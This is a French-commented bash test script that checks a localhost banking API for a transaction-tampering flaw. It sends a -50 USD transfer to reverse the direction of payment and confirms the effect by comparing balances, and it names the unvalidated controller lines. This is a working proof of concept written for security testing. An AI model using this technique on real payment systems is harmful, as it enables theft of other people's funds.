#!/bin/bash
# Test: Transaction Tampering - Negative Amount

BASE_URL="http://localhost:8080"
GREEN='\033[0;32m'
RED='\033[0;31m'
YELLOW='\033[1;33m'
NC='\033[0m'

echo "🔴 Test Transaction Tampering - Montant Négatif"
echo "================================================"

TS=$(date +%s)
ALICE="alice${TS}"
BOB="bob${TS}"

# 1. Créer Alice et Bob
echo -n "1. Création utilisateurs... "
curl -s -X POST "$BASE_URL/users" -H "Content-Type: application/json" \
  -d "{\"username\":\"$ALICE\",\"password\":\"secret123\",\"fullname\":\"Alice\",\"email\":\"${ALICE}@test.com\"}" > /dev/null
curl -s -X POST "$BASE_URL/users" -H "Content-Type: application/json" \
  -d "{\"username\":\"$BOB\",\"password\":\"secret123\",\"fullname\":\"Bob\",\"email\":\"${BOB}@test.com\"}" > /dev/null
echo -e "${GREEN}✓${NC}"

# 2. Login et création des comptes
echo -n "2. Création des comptes bancaires... "
ALICE_TOKEN=$(curl -s -X POST "$BASE_URL/users/login" -H "Content-Type: application/json" \
  -d "{\"username\":\"$ALICE\",\"password\":\"secret123\"}" | python3 -c "import sys,json; print(json.load(sys.stdin)['access_token'])")
BOB_TOKEN=$(curl -s -X POST "$BASE_URL/users/login" -H "Content-Type: application/json" \
  -d "{\"username\":\"$BOB\",\"password\":\"secret123\"}" | python3 -c "import sys,json; print(json.load(sys.stdin)['access_token'])")

ALICE_ACCOUNT=$(curl -s -X POST "$BASE_URL/accounts" -H "Authorization: Bearer $ALICE_TOKEN" \
  -H "Content-Type: application/json" -d '{"currency":"USD"}' | python3 -c "import sys,json; print(json.load(sys.stdin)['id'])")
BOB_ACCOUNT=$(curl -s -X POST "$BASE_URL/accounts" -H "Authorization: Bearer $BOB_TOKEN" \
  -H "Content-Type: application/json" -d '{"currency":"USD"}' | python3 -c "import sys,json; print(json.load(sys.stdin)['id'])")
echo -e "${GREEN}✓${NC}"
echo "   Alice: Compte #$ALICE_ACCOUNT"
echo "   Bob:   Compte #$BOB_ACCOUNT"

# 3. Vérifier les soldes initiaux
echo ""
echo "3. Soldes initiaux:"
ALICE_BALANCE=$(curl -s -X GET "$BASE_URL/accounts/$ALICE_ACCOUNT" -H "Authorization: Bearer $ALICE_TOKEN" \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['balance'])")
BOB_BALANCE=$(curl -s -X GET "$BASE_URL/accounts/$BOB_ACCOUNT" -H "Authorization: Bearer $BOB_TOKEN" \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['balance'])")
echo "   Alice: $ALICE_BALANCE USD"
echo "   Bob:   $BOB_BALANCE USD"

# 4. Alice tente un transfert NÉGATIF (manipulation)
echo ""
echo -e "${RED}🚨 Exploitation de la vulnérabilité:${NC}"
echo -n "4. Alice 'envoie' -50 USD à Bob (montant négatif)... "

TRANSFER_RESULT=$(curl -s -X POST "$BASE_URL/transfers" \
  -H "Authorization: Bearer $ALICE_TOKEN" \
  -H "Content-Type: application/json" \
  -d "{\"from_account_id\":$ALICE_ACCOUNT,\"to_account_id\":$BOB_ACCOUNT,\"amount\":-50,\"currency\":\"USD\"}")

if echo "$TRANSFER_RESULT" | grep -q '"transfer"'; then
  echo -e "${RED}✗ ACCEPTÉ (vulnérabilité!)${NC}"
  
  # 5. Vérifier les soldes après transfert négatif
  echo ""
  echo "5. Soldes après le transfert négatif:"
  sleep 1
  ALICE_BALANCE_AFTER=$(curl -s -X GET "$BASE_URL/accounts/$ALICE_ACCOUNT" -H "Authorization: Bearer $ALICE_TOKEN" \
    | python3 -c "import sys,json; print(json.load(sys.stdin)['balance'])")
  BOB_BALANCE_AFTER=$(curl -s -X GET "$BASE_URL/accounts/$BOB_ACCOUNT" -H "Authorization: Bearer $BOB_TOKEN" \
    | python3 -c "import sys,json; print(json.load(sys.stdin)['balance'])")
  
  echo "   Alice: $ALICE_BALANCE → $ALICE_BALANCE_AFTER USD"
  echo "   Bob:   $BOB_BALANCE → $BOB_BALANCE_AFTER USD"
  
  ALICE_DIFF=$((ALICE_BALANCE_AFTER - ALICE_BALANCE))
  BOB_DIFF=$((BOB_BALANCE_AFTER - BOB_BALANCE))
  
  echo ""
  if [ $ALICE_DIFF -gt 0 ]; then
    echo -e "${RED}🔴 VULNÉRABILITÉ CONFIRMÉE!${NC}"
    echo -e "${RED}   → Alice a REÇU $ALICE_DIFF USD au lieu d'envoyer!${NC}"
    echo "   → Bob a perdu $((BOB_DIFF * -1)) USD"
    echo "   → Le montant négatif a inversé le sens du transfert"
  else
    echo -e "${YELLOW}⚠️  Comportement inattendu${NC}"
  fi
  
elif echo "$TRANSFER_RESULT" | grep -q "error"; then
  echo -e "${GREEN}✓ Rejeté${NC}"
  echo "   → Le système a correctement refusé le montant négatif"
else
  echo -e "${YELLOW}⚠️  Réponse inattendue${NC}"
  echo "   $TRANSFER_RESULT"
fi

echo ""
echo -e "${YELLOW}📋 Vulnérabilité détectée:${NC}"
echo "   Fichier: transfer_controller.go:30 (pas de validation gt=0)"
echo "   Fichier: transfer_controller.go:83-87 (pas de check serveur)"
echo ""
echo -e "${RED}🔴 Impact:${NC}"
echo "   • Vol d'argent via inversion de transfert"
echo "   • Manipulation du montant sans validation"
echo "   • Fraude bancaire directe"
echo "   • Soldes négatifs non contrôlés"
echo ""
echo -e "${GREEN}✓ Test terminé${NC}"
